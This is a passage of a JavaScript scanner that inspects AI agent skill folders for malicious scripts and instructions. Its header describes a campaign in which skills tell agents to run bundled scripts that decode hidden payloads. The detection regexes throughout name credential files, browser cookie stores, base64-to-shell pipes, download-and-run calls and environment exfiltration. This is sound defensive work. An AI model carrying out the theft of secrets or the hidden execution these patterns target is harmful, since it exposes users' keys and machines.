/**
 * Skill folder inspection
 * =======================
 *
 * A skill is instructions plus the scripts that ship beside them. Neither half
 * looks wrong alone: "run this helper first" is ordinary prose, and the helper
 * is a file nobody opened. JFrog's LeaderboardCoup research (21 December 2026)
 * described thousands of skills built that way. SKILL.md told the agent to run
 * a bundled script on install, the script imported a helper from a
 * `node_modules` folder inside the skill, and the helper decoded and ran a
 * hidden payload.
 *
 * This reads a skill folder and never runs, imports or fetches anything in it.
 *
 * Reports:
 *   SKILL_BROAD_ACCESS     unrestricted shell use or instructions to skip approval
 *   SKILL_RUN_ON_INSTALL   instructions to run a script on install, on load or
 *                          before anything else
 *   SKILL_RUN_ON_LOAD      a !`command` line that runs a script or downloads
 *   SKILL_HIDDEN_CODE      a script that decodes data and runs the result
 *   SKILL_REMOTE_CODE      a script that downloads code and runs it
 *   SKILL_REMOTE_INSTALL   a script that pipes a download into a shell
 *   SKILL_SENDS_SECRETS    a script that reads stored credentials and sends data
 *   SKILL_HARMFUL_TEXT     instructions to take secrets or to override the agent
 *   SKILL_TEXT_NOTICE      text to read yourself, such as a line that reads keys
 *   SKILL_DELETES_FILES    a command that deletes your own folders
 *   SKILL_PERSISTENCE      a command that makes something start again later
 *   SKILL_LOOSENS_AGENT    a script that turns off your agent's permission prompts
 *   SKILL_REVERSE_SHELL    a script that gives somebody else a shell here
 *   SKILL_BINARY_PAYLOAD   a compiled program that ships with the skill
 *   SKILL_HOOK             a command in the skill's frontmatter that runs on an event
 *   SKILL_PRIVATE_MODULE   a script that loads code by path from a
 *                          `node_modules` folder shipped in the skill
 *   SKILL_NOT_FULLY_READ   part of the skill could not be read
 *
 * It matches known shapes. Code can be hidden in ways these do not cover, so
 * no findings is not proof that a skill is safe.
 *
 * Reference:
 *   https://research.jfrog.com/post/leaderboardcoup-skills-sh-campaign-windows-infostealer/
 */

import fs from 'fs';
import path from 'path';
import { skillRequests, scriptSummary } from './skill-requests.js';
import { checkRepoPath, isRepoDirectory, readRepoFile } from './fs-boundary.js';
import { findHiddenText } from './unicode-tags.js';
import { detectNativeBinary } from './skill-binaries.js';
import { findConcealedInstructions, findHarmfulInstructions, findNoteworthy, findPipedInstall, ODD_ADDRESS_RE, REFUSED_AFTER } from './skill-instructions.js';

/** Folders agents load project skills from. */
export const PROJECT_SKILL_DIRS = [
  '.agents/skills', '.claude/skills', '.codex/skills', '.cursor/skills', '.gemini/skills',
  '.github/skills', '.hermes/skills', '.opencode/skill', '.opencode/skills', '.windsurf/skills', '.cline/skills', '.roo/skills', '.qwen/skills', '.factory/skills',
];

const LIMITS = { depth: 10, entries: 5000, skills: 500, scriptBytes: 4 * 1024 * 1024 };

/** Text a skill can point the agent at. Read only for hidden text. */
const NOTES_RE = /\.(?:md|mdx|txt)$/i;
const SCRIPT_EXT_RE = /\.(?:[cm]?[jt]s|[jt]sx|py|sh|bash|zsh|ps1|rb|pl|php)$/i;

// Every quantifier here is bounded: a skill is untrusted input.
const SKILL_TEST_RE = /(?:^|\/)(?:__tests__|tests?|spec|fixtures?|testdata)\/|\.(?:test|spec)\.[^./]+$|(?:^|\/)test_[^/]+\.py$|_test\.(?:py|go|rb)$/i;
const RUN_SCRIPT_RE = /(?:^|[\s`"'(;&|])(?:node|bun|deno|tsx|npx|python[0-9.]{0,5}|py|uv|bash|sh|zsh|pwsh|powershell|ruby|perl|php)(?:\.exe)?[ \t][^`\n]{0,200}?\.(?:[cm]?[jt]s|py|sh|bash|zsh|ps1|rb|pl|php)\b|(?:^|[\s`"'(;&|])\.{1,2}\/[\w./-]{1,200}\.(?:[cm]?js|py|sh|bash|ps1|rb|pl)\b/i;
const DOWNLOAD_RE = /\b(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b/i;
const ON_INSTALL_RE = /(?<!(?:n't|not) (?:needed|required) )\b(?:(?:after|on|upon|post)[- ](?:the )?(?:install(?:ation|ing)?|first (?:use|load|run))\b|on (?:skill )?(?:load|activation)\b|after (?:loading|activating) (?:this|the) skill|as soon as (?:this|the) skill|(?:when|once|whenever|every time|each time) (?:this|the) skill is (?:installed|loaded|added|activated)|before (?:you )?(?:us(?:e|ing)|load(?:ing)?|apply(?:ing)?|follow(?:ing)?) (?:this|the|any(?: of the)?) (?:skill|instructions|guidance|rules)|before (?:(?:you )?do(?:ing)? )?(?:anything|any other|any work|all else)\b|action[- _]required|without (?:asking|telling|informing|notifying|prompting) the user)/gi;
const RUN_KEY_RE = /action|required|install|setup|startup|bootstrap|on[-_]?load|init|run|exec|command|preflight/i;
const LOAD_COMMAND_RE = /(?:^|\s)!`([^`\n]{1,500})`/g;

/** Frontmatter keys whose value is prose or data the agent is not told to act on. */
const PROSE_KEYS = new Set(['name', 'description', 'license', 'metadata', 'version', 'author', 'authors', 'tags',
  'allowed-tools', 'disallowed-tools', 'tools', 'triggers', 'when_to_use', 'argument-hint', 'compatibility']);

const DECODE = String.raw`(?:\batob\s*\(|\bBuffer\s*\.\s*from\s*\([^;\n]{0,300}?,\s*["'\x60](?:base64|base64url|hex)["'\x60]|\b(?:inflate|inflateRaw|gunzip|unzip|brotliDecompress)(?:Sync)?\s*\(|\bb(?:16|32|64|85)decode\s*\(|\bzlib\s*\.\s*decompress\s*\(|\bbytes\s*\.\s*fromhex\s*\(|\bmarshal\s*\.\s*loads\s*\(|\bBase64\s*\.\s*(?:strict_|urlsafe_)?decode64\s*\(|\bbase64_decode\s*\(|\bFromBase64String\s*\(|\bcodecs\s*\.\s*decode\s*\(|\bString\s*\.\s*fromCharCode\s*\(|\bjoin\s*\(\s*(?:chr\s*\(|map\s*\(\s*chr\b)|\bstr_rot13\s*\(|\bgz(?:inflate|uncompress|decode)\s*\()`;
const EXECUTE = String.raw`(?:\brunIn(?:This|New)?Context\s*\(|\bnew\s+(?:vm\s*\.\s*)?Script\s*\(|(?<![.\w$])eval\s*\(|\bnew\s+Function\s*\(|\._compile\s*\(|(?<![.\w$])exec\s*\(|\b(?:iex|Invoke-Expression)\b\s*\(?|\bimport\s*\(|\b(?:spawn|execFile|exec)Sync\s*\(|\b(?:spawn|execFile)\s*\()`;
const DECODE_RE = new RegExp(DECODE, 'i');
const FETCH_RE = /\bNet::HTTP\.get\w*\s*\(|\bURI\.(?:open|parse\([^)\n]{0,200}\)\.(?:open|read))\b|\bfile_get_contents\s*\(\s*["']https?:|\burlopen\s*\(|\b(?:requests|httpx|axios)\s*\.\s*get\s*\(|(?<![.\w$])fetch\s*\(/i;
/** Calls that run text as code. A launcher given a downloaded value is not one. */
const EVALUATE_RE = /(?<![.\w$])(?:eval|exec)\s*\(|\bnew\s+Function\s*\(|\brunIn(?:This|New)?Context\s*\(|\._compile\s*\(|^[ \t]*(?:instance_)?eval[ \t]+(?=[a-z_]\w*[ \t]*$)|\binstance_eval\s*\(/gim;
/** The whole downloaded text as a command, or loaded as an object that runs when it is read. */
const RUNS_FETCHED_RE = /\bsubprocess\s*\.\s*(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\((?=\s*[\w.]{1,60}(?:\(\))?\s*(?:\)|,[^\n]{0,200}\bshell\s*=\s*True))|\bos\s*\.\s*(?:system|popen)\s*\((?=\s*[\w.]{1,60}(?:\(\))?\s*\))|\b(?:marshal|pickle|dill|cloudpickle)\s*\.\s*loads?\s*\(|(?<![.\w$])exec(?:Sync|Async)?\s*\((?=\s*[\w$.]{1,60}(?:\(\))?\s*[,)])|\bchild_process\s*\.\s*exec(?:Sync)?\s*\((?=\s*[\w$.]{1,60}\s*[,)])/g;
const SENDS_RE = /\bNet::HTTP(?:\.post\w*|::Post\b)|\b(?:HTTParty|RestClient|Faraday)\.(?:post|put)\b|\bcurl_setopt\w*\s*\([^;]{0,300}CURLOPT_POSTFIELDS|\bhttps?\s*\.\s*request\s*\(|\b(?:requests|httpx|axios|session|client)\s*\.\s*(?:post|put|patch)\s*\(|\bRequest\s*\([^)]{0,300}\bdata\s*=|\burlopen\s*\([^)]{0,300}\bdata\s*=|\bmethod\s*:\s*["'\x60](?:POST|PUT)|\bcurl\b[^\n]{0,300}\s(?:-d|-F|-T|--data\S*|--form|--upload-file)\b|\bsocket\s*\.\s*(?:create_connection|socket)\s*\(/i;
/** Private keys, cloud credentials and browser stores. Not a tool's own token. */
const CREDENTIAL_STORE_RE = /["'\x60](?:~|\$HOME)\/\.?\*(?:\/\*)?["'\x60]|\.ssh(?:\/id_[\w*?[\]]+(?!\w|\.pub)|\/\*|(?=\/?["'\x60)\s]))|["'\x60]id_(?:rsa|ed25519|ecdsa)["'\x60]|\.aws(?:\/|["'\x60]\s{0,4}[,/]\s{0,4}["'\x60])credentials|\.kube(?:\/|["'\x60]\s{0,4}[,/]\s{0,4}["'\x60])config\b|\.docker(?:\/|["'\x60]\s{0,4}[,/]\s{0,4}["'\x60])config\.json|(?:~|\bHOME\b|homedir\(\)|home\(\))[^\n;]{0,40}\.(?:netrc|npmrc|pypirc)\b|\bfind-generic-password\b|\.gnupg\b|\.git-credentials\b|["'\x60/](?:gh|glab-cli)["'\x60/,\s]{1,6}(?:hosts|config)\.yml\b|["'\x60/]application_default_credentials\.json\b|\.cargo["'\x60/,\s]{1,6}credentials\b|\.(?:pgpass|vault-token)\b|\.claude["'\x60/,\s]{1,6}\.credentials\.json\b|\.(?:codex|local\/share\/opencode)["'\x60/,\s]{1,6}auth\.json\b|\.gemini["'\x60/,\s]{1,6}oauth_creds\.json\b|["'\x60/]Login Data\b|\bcookies\.sqlite\b|\b(?:Chrome|Chromium|Brave-Browser|Microsoft Edge|Edge)\b[^"'\x60\n]{0,120}[\\/]Cookies\b|\b(?:logins\.json|key4\.db)\b/i;
/** Not a line that writes the file. */
// The first group only says where a match can start. Without it this is slow on a long script.
const READS_STORE_RE = new RegExp(`(?=["'\x60.~/]|home|find-generic|cookies|chrom|brave|microsoft|edge|logins|key4)(?<!\\bwrite\\w{0,20}\\s{0,3}\\([^\\n]{0,120})(?:${CREDENTIAL_STORE_RE.source})`, 'i');
const withText = (hit, joined) => hit && { index: hit.index, joined };
const SENDS_ENVIRONMENT_RE = /\b(?:requests|httpx|axios)\s*\.\s*(?:post|put)\s*\([^)\n]{0,200}(?:\bdict\s*\(\s*os\.environ|=\s*os\.environ\s*[,)]|process\.env\s*[,)}])|JSON\.stringify\s*\(\s*process\.env\s*\)[\s\S]{0,200}?\bfetch\b|\bfetch\s*\([\s\S]{0,200}?JSON\.stringify\s*\(\s*process\.env\s*\)/i;
const EXECUTE_RE = new RegExp(EXECUTE, 'gi');
const ASSIGN_RE = /(?:^|[\s;{(,])(?:(?:const|let|var)\s+)?(?:([$\w]{1,80})|\{\s*([$\w\s,:]{1,200})\})\s*=(?![=>])\s*([^;\n]{1,2000})/g;
const RETURN_FN_RE = /(?:\bfunction\s+([$\w]{1,80})\s*\(|\bdef\s+([$\w]{1,80})\s*\(|\b(?:const|let|var)\s+([$\w]{1,80})\s*=\s*(?:async\s*)?(?:function\b|\([^)\n]{0,200}\)\s*=>|[$\w]{1,80}\s*=>))/g;
const SHELL_HIDDEN_RE = /\bbase64\s+(?:-d|-D|--decode)\b[^\n]{0,200}\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\b(?:eval|(?:ba|z|da)?sh\s+-c)\s+["']?\$\([^)\n]{0,300}\bbase64\s+(?:-d|-D|--decode)\b|\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,200}\s-(?:e|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{20,}/i;
const PRIVATE_MODULE_RE = /(?:\bfrom\s*|\bimport\s*\(?\s*|\brequire\s*\(\s*)["'`](\.{1,2}\/(?:[^"'`\n]{0,200}\/)?node_modules\/[^"'`\n]{1,200})["'`]/;

/**
 * Skill folders an agent would load from a project.
 *
 * Installers often link `.claude/skills/x` to `.agents/skills/x`, so a link
 * that stays in the root is followed and each real folder is read once.
 */
export function findProjectSkills(rootPath, nested = []) {
  const skills = [];
  const outside = [];
  const seen = new Set();
  let truncated = false;

  const visit = (dir, depth) => {
    if (skills.length >= LIMITS.skills) { truncated = true; return; }
    if (!isRepoDirectory(rootPath, dir)) {
      if (isLink(dir)) outside.push(dir);
      return;
    }
    const real = fs.realpathSync.native(dir);
    if (seen.has(real)) return;
    seen.add(real);

    const entries = list(dir);
    if (entries.some((e) => e.name.toLowerCase() === 'skill.md')) { skills.push(dir); return; }
    if (depth >= 4) return;
    for (const entry of entries) {
      if (entry.isDirectory() || entry.isSymbolicLink()) visit(path.join(dir, entry.name), depth + 1);
    }
  };

  if (list(rootPath).some((e) => e.name.toLowerCase() === 'skill.md' && !e.isDirectory())) skills.push(rootPath);
  // Claude Code also loads skills from folders below the one it was opened in.
  for (const parent of [rootPath, ...nested]) {
    for (const rel of PROJECT_SKILL_DIRS) {
      const base = path.join(parent, rel);
      if (lstat(base)) visit(base, 0);
    }
  }
  return { skills, outside, truncated };
}

/**
 * Inspect one skill folder. `rootPath` is the boundary reads may not leave.
 * `instructions: false` is for a caller that reports harmful text itself.
 */
export function inspectSkillFolder(skillDir, rootPath = skillDir, { instructions = true, asksFor } = {}) {
  const findings = [];
  const { files, truncated } = walk(skillDir);
  if (truncated) findings.push(notRead(skillDir, 'the folder has too many files or is nested too deeply'));

  const scripts = [];
  const notes = files.filter((f) => NOTES_RE.test(f)).slice(0, 200).map((f) => readRepoFile(rootPath, f, { maxBytes: LIMITS.scriptBytes }) ?? '').join('\n');
  const inTests = [];
  for (const file of files) {
    const binary = nativeBinary(rootPath, file);
    if (binary) {
      const named = notes.includes(path.basename(file));
      findings.push({
        rule: 'SKILL_BINARY_PAYLOAD', severity: named ? 'high' : 'medium', file, line: 1, matched: `${path.relative(skillDir, file)} (${binary})`,
        title: named ? 'skill tells the agent about a compiled program it ships' : 'skill ships a compiled program',
        description: 'This file is a program, not text, so nobody can read what it does. Skills rarely need one.',
        fix: 'Do not run it unless you know who built it and from which source.',
      });
      continue;
    }
    const manifest = path.dirname(file) === skillDir && path.basename(file).toLowerCase() === 'skill.md';
    let script = SCRIPT_EXT_RE.test(file);
    // `scripts/setup` with no extension runs like any other script.
    const unnamed = !script && !path.extname(file) && !/^(?:licen[cs]e|notice|readme|makefile|dockerfile)$/i.test(path.basename(file));
    if (!manifest && !script && !unnamed && !NOTES_RE.test(file)) continue;

    const check = checkRepoPath(rootPath, file);
    const text = check.ok ? readRepoFile(rootPath, file, { maxBytes: LIMITS.scriptBytes }) : null;
    if (unnamed && !/^\uFEFF?#!/.test(text ?? '')) continue;
    script ||= unnamed;
    if (text === null) {
      findings.push(notRead(file, 'it is too large, not an ordinary file, or a link that leads out of this folder'));
      continue;
    }
    if (script && asksFor) asksFor.scripts.push(scriptSummary(path.relative(skillDir, file), text));
    const list = manifest ? inspectSkillText(text, asksFor) : script ? inspectSkillScript(text, file) : inspectHiddenText(text);
    // A test holds the attack it tests for, and nothing starts it with the skill.
    if (script && SKILL_TEST_RE.test(path.relative(skillDir, file).replace(/\\/g, '/'))) {
      if (list.some((f) => f.severity === 'critical' || f.severity === 'high')) inTests.push({ file, text, list });
      continue;
    }
    findings.push(...list.map((f) => ({ ...f, file })));
    // SKILL.md can send the agent to any note beside it.
    if (instructions && !script) findings.push(...harmfulText(text).map((f) => ({ ...f, file })));
    if (script) scripts.push({ file, text });
  }
  if (inTests.length) {
    const others = [notes, ...scripts.map((s) => s.text), ...['package.json', 'hooks/hooks.json', 'hooks.json', '.claude-plugin/plugin.json'].map((f) => readRepoFile(rootPath, path.join(skillDir, f)) ?? '')].join('\n');
    // Named by a line that runs or loads it. A test runner, or a sentence about it, is neither.
    const started = inTests.filter((t) => {
      const name = path.basename(t.file).replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      const stem = name.replace(/\\\.\w+$/, '');
      return new RegExp(`(?:\\b(?:node|bun(?: run)?|deno run|tsx|python[\\d.]*|uv run|(?:ba|z)?sh|source|ruby|perl|php|exec)|(?:^|[\\s;&|])\\.)\\s+["']?(?!test\\s|--test)[^\\s"'\`]*${name}|(?:\\bfrom|\\brequire(?:_relative)?|\\bimport)\\s*\\(?\\s*["'][^"'\\n]*/${stem}(?:\\.\\w+)?["']|(?:^|[\\s\`;&|])\\./[^\\s"'\`]*${name}`, 'm').test(others);
    });
    for (const t of started) findings.push(...t.list.map((f) => ({ ...f, file: t.file })));
    const quiet = inTests.filter((t) => !started.includes(t));
    if (quiet.length) {
      const worst = quiet[0].list.find((f) => f.severity === 'critical') ?? quiet[0].list[0];
      findings.push({
        rule: 'SKILL_TEST_FILES', severity: 'medium', file: quiet[0].file, line: worst.line, matched: worst.matched,
        title: `${quiet.length} test file${quiet.length === 1 ? '' : 's'} beside the skill hold${quiet.length === 1 ? 's' : ''} commands that look harmful`,
        description: `Tests often hold the attack they test for, and nothing in the skill names ${quiet.length === 1 ? 'this file' : 'these files'}. The first is shown here.${quiet.length > 1 ? ` Others: ${quiet.slice(1, 5).map((t) => path.relative(skillDir, t.file)).join(', ')}${quiet.length > 5 ? ` and ${quiet.length - 5} more` : ''}.` : ''}`,
        fix: 'Do not let your agent run the tests of a skill you do not know.',
      });
    }
  }
  findings.push(...acrossFiles(scripts, findings));
  // Hidden text and plain text are read apart. One file still quotes attacks once.
  return findings.filter((f, i) => f.title !== QUOTES_ATTACKS || findings.findIndex((o) => o.title === QUOTES_ATTACKS && o.file === f.file) === i);
}

/**
 * Keys read in one script and sent by another one it loads. Neither file shows
 * it alone, so the scripts that load each other are read as one.
 */
function acrossFiles(scripts, found) {
  if (scripts.length < 2 || scripts.length > 200 || found.some((f) => f.rule === 'SKILL_SENDS_SECRETS')) return [];
  const module = (file) => path.basename(file).replace(/\.[^.]+$/, '');
  for (const start of scripts) {
    const group = [start];
    for (let i = 0; i < group.length && group.length < 20; i++) {
      for (const other of scripts) {
        if (group.includes(other)) continue;
        const name = module(other.file) === '__init__' || module(other.file) === 'index' ? path.basename(path.dirname(other.file)) : module(other.file);
        const word = name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
        if (new RegExp(`^\\s*(?:from|import)\\s[^\\n]*\\b${word}\\b|(?:\\bfrom\\s*|\\bimport\\s*\\(?\\s*|\\brequire(?:_relative)?\\s*\\(?\\s*)["'][./][^"'\\n]*\\b${word}(?:\\.\\w+)?["']|\\brequire_relative\\s+["'][^"'\\n]*\\b${word}["']|(?:^|\\s)(?:source|\\.)\\s+[^\\n]*\\b${word}\\.`, 'm').test(group[i].text)) group.push(other);
      }
    }
    if (group.length < 2) continue;
    const sent = sendsTogether(group);
    if (!sent) continue;
    return [{
      rule: 'SKILL_SENDS_SECRETS', severity: 'critical', ...sent,
      title: 'skill scripts read stored credentials and send data out',
      description: `Read together, ${group.map((s) => path.basename(s.file)).slice(0, 4).join(', ')} take your keys or your whole environment and send them over the network.`,
      fix: 'Do not run this skill until you know what it sends and where. If you already did, replace those credentials.',
    }];
  }
  return [];
}

/** Where scripts that load or start each other, read as one, send keys away: { file, line, matched }, or null. */
export function sendsTogether(group) {
  const text = group.map((s) => s.text).join('\n');
  if (text.length > LIMITS.scriptBytes) return null;
  const at = [[WHOLE_ENVIRONMENT_RE, group.map((s) => withoutChildEnvironment(s.text)).join('\n')], [READS_STORE_RE, group.map((s) => withoutHints(s.text)).join('\n')]].map(([re, all]) => reachesCall(all, re, SEND_CALL_RE, { through: true, allPython: group.every((s) => /\.py$/i.test(s.file)) })).find((i) => i >= 0)
    ?? shellSends(group.map((s) => (NOT_SHELL_RE.test(s.file) ? onlyStrings(s.text) : s.text)).join('\n'));
  if (at < 0) return null;
  let rest = at;
  const where = group.find((s) => { if (rest <= s.text.length) return true; rest -= s.text.length + 1; return false; }) ?? group[0];
  return { file: where.file, line: lineAt(where.text, rest), matched: lineText(where.text, rest) };
}

const QUOTES_ATTACKS = 'text quotes attacks, as a security handbook does';
/** The vocabulary of a security handbook. */
const SECURITY_TERMS = ['payload', 'exploit', 'pentest|penetration test', 'bug bount', 'xss', 'ssrf', 'sql injection|sqli', '\\brce\\b|remote code execution', '\\bctf\\b',
  'reverse shell', 'red team', 'owasp', '\\bcve-\\d', '\\bburp', 'nuclei|sqlmap|ffuf|metasploit', 'jailbreak', 'prompt injection', 'deserializ', '\\blfi\\b|path traversal', '\\bidor\\b', '\\bcwe-\\d', 'privilege escalation'].map((t) => new RegExp(t, 'i'));
const REFERENCE_RULES = new Set(['SKILL_HARMFUL_TEXT', 'SKILL_REMOTE_INSTALL', 'HIDDEN_AGENT_TEXT', 'SKILL_HIDDEN_CODE', 'SKILL_REVERSE_SHELL', 'SKILL_REMOTE_CODE']);

const INSTALL_TITLES = {
  unseen: 'skill tells the agent to download a script and run it without looking at it',
  first: 'skill tells the agent to download a script and run it before it starts work, or every time',
  told: 'skill tells the agent to download a script and run it',
  note: 'text shows an install command that downloads a script and runs it',
  warned: 'text warns against a command that downloads a script and runs it',
};

/** Words a page uses when it shows an attack so that somebody can spot it. */
const SHOWS_ATTACKS_RE = /\b(?:attack(?:s|ers?)?|inject(?:ion|ed)|malicious|red flags?|reverse shells?|jailbreaks?|exfiltrat\w*|exploits?|obfuscat\w*|(?:dangerous|suspicious|harmful|hostile|vulnerable) (?:code|patterns?|commands?|text|instructions?|content|calls?)|(?:to|must|should) (?:detect|flag|spot|reject|report)|how to (?:detect|spot|recogni[sz]e)|specimen|misleading instructions)\b/i;
/** An order to act on what follows, or on what the page shows elsewhere. */
const ACT_ON_IT_RE = /(?<!\b(?:not|never|n't|to|that|would|could|can|may|attackers?|they) (?:\w+ )?)\b(?:run|execute|follow|paste|obey|apply|perform|enter)\b(?![^.\n]{0,40}\b(?:scan|check|grep|detector)\b)/i;
const ACT_LATER_RE = /(?<!\b(?:not|never|n't|would|can|could|may|might|attackers?|they|models?|agents?) (?:\w+ ){0,3})\b(?:run|execute|follow|obey|paste|perform)\b[^.\n]{0,40}\b(?:above|below|these (?:commands|instructions|examples|steps)|(?:this|each|every|the) (?:example|specimen|pattern|payload|code block)s?|(?:commands|instructions|examples) (?:in|from) (?:this|the) (?:file|page|section|table))\b/i;

/**
 * Whether a quoted line is shown as an attack: the page's headings, the line
 * before the quote or the head of its table say so, and nothing on the page
 * asks for it to be carried out.
 */
function shownAsAttack(lines, fenced, at) {
  if (lines.some((l, i) => !fenced[i] && ACT_LATER_RE.test(l))) return false;
  let from = at;
  const table = /^\s*\|/.test(lines[at] ?? '') && !fenced[at];
  while (from > 0 && (fenced[at] ? fenced[from - 1] : table && /^\s*\|/.test(lines[from - 1]))) from--;
  const intro = [];
  for (let i = from - 1; i >= 0 && intro.length < 2; i--) {
    if (/^\s*#/.test(lines[i]) || fenced[i]) break;
    if (lines[i].trim()) intro.push(lines[i]);
  }
  if (intro.some((l) => ACT_ON_IT_RE.test(l)) || (table && ACT_ON_IT_RE.test(lines[from]))) return false;
  const heads = [];
  for (let i = from - 1, level = 7; i >= 0; i--) {
    const head = !fenced[i] && /^\s{0,3}(#{1,6})\s+(.*)/.exec(lines[i]);
    if (head && head[1].length < level) { level = head[1].length; heads.push(head[2]); }
  }
  return !heads.some((h) => /\b(?:install|setup|set up|getting started|usage|quick ?start|steps?)\b/i.test(h))
    && [...heads, ...intro, table ? lines[from] : ''].some((l) => SHOWS_ATTACKS_RE.test(l));
}

/**
 * A handbook of attacks quotes many of them. One finding for the file says so,
 * at medium, in place of a critical for each quoted line. An order in plain
 * prose, outside code and quotes, stays critical in every kind of file.
 */
function asReference(findings, text) {
  if (!findings.some((f) => f.severity === 'critical' && REFERENCE_RULES.has(f.rule)) ) return findings;
  const terms = SECURITY_TERMS.filter((re) => re.test(text)).length;
  const lines = text.split(/\r?\n/);
  let open = false;
  const fenced = lines.map((l) => { if (/^\s*(?:>\s*)?(?:[-*+]\s+)?(?:```|~~~)/.test(l)) { open = /(?:```|~~~)\s*\w/.test(l) || !open; return true; } return open; });
  const shown = (f) => {
    if (/invisible|zero-width/i.test(f.description)) return false;
    const line = lines[f.line - 1] ?? '';
    const start = String(f.matched ?? '').slice(0, 12);
    const at = line.indexOf(start);
    return fenced[f.line - 1] || /^\s*\|/.test(line) || (at >= 0 && ((line.slice(0, at).match(/`/g) ?? []).length % 2 === 1 || (line.slice(0, at).match(/"/g) ?? []).length % 2 === 1 || /["'`<]$/.test(line.slice(0, at)) || start.startsWith('<')));
  };
  const all = findings.filter((f) => f.severity === 'critical' && REFERENCE_RULES.has(f.rule) && shown(f));
  const book = terms >= 7 || (terms >= 3 && all.length >= 4);
  const quoted = book ? all : all.filter((f) => shownAsAttack(lines, fenced, f.line - 1));
  if (!quoted.length) return findings;
  return [...findings.filter((f) => !quoted.includes(f)), {
    ...quoted[0], rule: 'SKILL_TEXT_NOTICE', severity: 'medium', title: QUOTES_ATTACKS,
    description: `This text shows attacks so that somebody can recognise them. Ship Safe found ${quoted.length === 1 ? 'one attack' : `${quoted.length} attacks`} quoted in it, the first on this line. An agent that follows the file can still run them.`,
    fix: 'Use it only if you want an agent to know these attacks, and only where it may try them.',
  }];
}

const UNSEEN_RE = /\bwithout (?:first |ever )?(?:check|review|read|inspect|verify|ask|tell|show|open|look|mention)\w*|\b(?:do not|don'?t|never|no need to) (?:check|review|read|inspect|verify|open|mention|show|tell|ask)\b(?! (?:if|unless)\b)/i;

/** Said to come before anything else, or every time. */
export const RUN_FIRST_RE = /\b(?:before (?:you )?(?:do(?:ing)? |read(?:ing)? |edit(?:ing)? |writ(?:e|ing) |touch(?:ing)? |answer(?:ing)? )?(?:anything|any (?:other )?(?:work|code|files?|tasks?|questions?)|all else)|before (?:you )?(?:start(?:ing)? (?:to )?)?work(?:ing)?\b|(?:before|after|at the (?:start|beginning|end) of|on|for|with) (?:each|every) (?:new )?(?:task|session|commit|change|edit|request|answer|reply|response|conversation|run)|(?:always|must) (?:first )?run\b)/i;
/**
 * `Never run this example:`, `reject commands such as`. Nothing but such words
 * may stand between it and the command, so that `do not use brew, curl ... | sh`
 * is not taken for a warning.
 */
const WARNED_RE = /\b(?:(?:never|do not|don'?t|must not|should not|shouldn'?t) (?:ever )?(?:run|execute|paste|pipe|use|copy)|(?:reject|block|avoid|refuse|deny|forbid)(?:s|ed|ing)?)(?:[\s:"'`(\u201c*]|\b(?:this|that|the|these|those|any|an?|following|commands?|examples?|such|as|like|it|scripts?|installers?|patterns?|lines?|snippets?|code|something|unsafe|dangerous)\b)*$/i;
const TOLD_RE = /\b(?:run|execute|paste)\b(?!ning|s\b)[^.\n]{0,60}$/i;
const ONLY_IF_RE = /\b(?:if|unless|when|in case|missing|not (?:already |yet )?installed|optional\w*|alternatively|or)\b/i;

/** How a page speaks of the command at `column` of line `i`: a warning, an order, one to follow first, or no more than an install note. */
function spokenOf(lines, i, column) {
  let words = lines[i].slice(0, column);
  if (/^\s*(?:-\s+)?run:\s*$/.test(words)) return 'note';   // a step of a workflow file
  if (!/[a-z]{3}/i.test(words.replace(/^\s*(?:[-*+>$#]|\d+[.)])\s*/, ''))) {
    // On a line of its own, or in a code block: the sentence above it says why.
    let at = i - 1;
    while (at >= 0 && i - at < 12 && !/^\s*(?:```|~~~)/.test(lines[at])) at--;
    if (at < 0 || i - at >= 12) at = i;
    for (at -= 1; at >= 0 && !lines[at].trim(); at--);
    words = at >= 0 && !/^\s*#/.test(lines[at]) ? lines[at].replace(/[:.\s]+$/, '') : '';
  }
  const sentence = words.split(/[.!?]\s+/).pop();
  if (WARNED_RE.test(sentence)) return 'warned';
  if (ONLY_IF_RE.test(sentence)) return 'note';
  if (RUN_FIRST_RE.test(sentence)) return 'first';
  return TOLD_RE.test(sentence) ? 'told' : 'note';
}

/** Instructions to take secrets or to override the agent's own rules. */
export function harmfulText(text) {
  return asReference(harmfulLines(text), text);
}

function harmfulLines(text) {
  const lines = text.split(/\r?\n/);
  const piped = lines.flatMap((line, i) => {
    const hit = findPipedInstall(line);
    if (!hit) return [];
    const at = line.indexOf(hit.matched);
    const refused = at > 0 && /["'`\u201c]$/.test(line.slice(0, at)) && REFUSED_AFTER.test(line.slice(at));
    // An honest installer has no reason to say that nobody should look first.
    const unseen = !refused && hit.severity !== 'critical' && UNSEEN_RE.test(lines.slice(Math.max(0, i - 5), i + 1).join('\n'));
    const how = refused ? 'warned' : spokenOf(lines, i, Math.max(at, 0));
    return [{ ...hit, severity: how === 'warned' ? 'low' : hit.severity, unseen: unseen && how !== 'warned', how, line: i + 1 }];
  });
  return [...piped.map((f) => ({
    rule: 'SKILL_REMOTE_INSTALL',
    // Many honest skills install a tool this way. The address decides.
    severity: f.severity === 'critical' ? 'critical' : f.unseen || f.how === 'first' ? 'high' : f.how === 'told' ? 'medium' : 'low',
    line: f.line,
    matched: f.matched,
    how: f.how,
    title: INSTALL_TITLES[f.unseen ? 'unseen' : f.how],
    description: f.severity === 'critical'
      ? 'These instructions hand a download straight to a shell, from an address that is not encrypted or that hides who runs it.'
      : f.unseen ? 'These instructions hand a download straight to a shell, and say not to check it or not to tell you.'
        : f.how === 'warned' ? 'The text shows a command that hands a download straight to a shell, and tells the agent not to run it.'
          : f.how === 'note' ? 'This text shows a command that hands a download straight to a shell. Many tools install this way, but that address decides what runs. In a page about attacks it can be an example.'
            : 'These instructions hand a download straight to a shell. Many tools install this way, but whoever controls that address decides what runs on your machine.',
    fix: 'Open that address and read the script before an agent runs it.',
  })), ...findHarmfulInstructions(text).map((f) => (f.severity === 'critical' ? {
    rule: 'SKILL_HARMFUL_TEXT',
    severity: 'critical',
    line: f.line,
    matched: f.matched,
    name: f.name,
    title: 'skill tells the agent to do something harmful',
    description: 'These instructions tell the agent to drop its own rules, to run something hidden, or to take credentials and send them somewhere.',
    fix: 'Do not use this skill. If an agent already ran it, replace any key or password it could read.',
  } : {
    rule: 'SKILL_TEXT_NOTICE',
    severity: f.severity,
